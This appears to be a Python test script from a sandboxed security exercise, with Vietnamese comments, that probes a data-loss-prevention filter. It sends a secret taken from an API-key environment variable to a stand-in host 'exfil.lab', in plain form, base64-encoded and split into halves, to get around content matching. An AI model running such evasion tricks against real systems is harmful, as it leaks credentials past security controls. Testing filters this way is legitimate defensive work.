"""Bài thưởng · chạy TRONG sandbox: gửi tới host ĐÃ được cho phép (exfil.lab) để thử bộ lọc theo nội dung.

Chỉ gửi tới listener local (exfil.lab → 127.0.0.1), mang canary giả. Mỗi lần gửi có timeout, tổng 5 request.
python3 submission/2A202603486/scripts/dlp_test.py "$LOGIX_API_KEY"
"""
import base64
import json
import sys
import urllib.error
import urllib.request

sys.path.insert(0, "probes")
from probes import EXFIL_URL, REASONS, exfil_probe  # noqa: E402

canary = sys.argv[1]


def post(case: str, body: str) -> dict:
    try:
        with urllib.request.urlopen(EXFIL_URL, data=body.encode(), timeout=3) as r:
            return {"case": case, "status": r.status}
    except urllib.error.HTTPError as e:
        return {"case": case, "status": e.code, "reason": e.read().decode(errors="replace")[:200]}
    except OSError as e:
        return {"case": case, "error": f"{type(e).__name__}: {e}"}


half = len(canary) // 2
result = {
    "exfil_probe": exfil_probe(canary),              # probe 5 gốc: POST nguyên văn canary
    "exfil_probe_reason": REASONS.get("exfiltration"),
    "cases": [
        post("hợp lệ: body 'ping' (không chứa secret)", "ping"),
        post("secret dạng base64", base64.b64encode(canary.encode()).decode()),
        post("secret chia đôi, phần 1", canary[:half]),
        post("secret chia đôi, phần 2", canary[half:]),
    ],
}
print(json.dumps(result, indent=2, ensure_ascii=False))
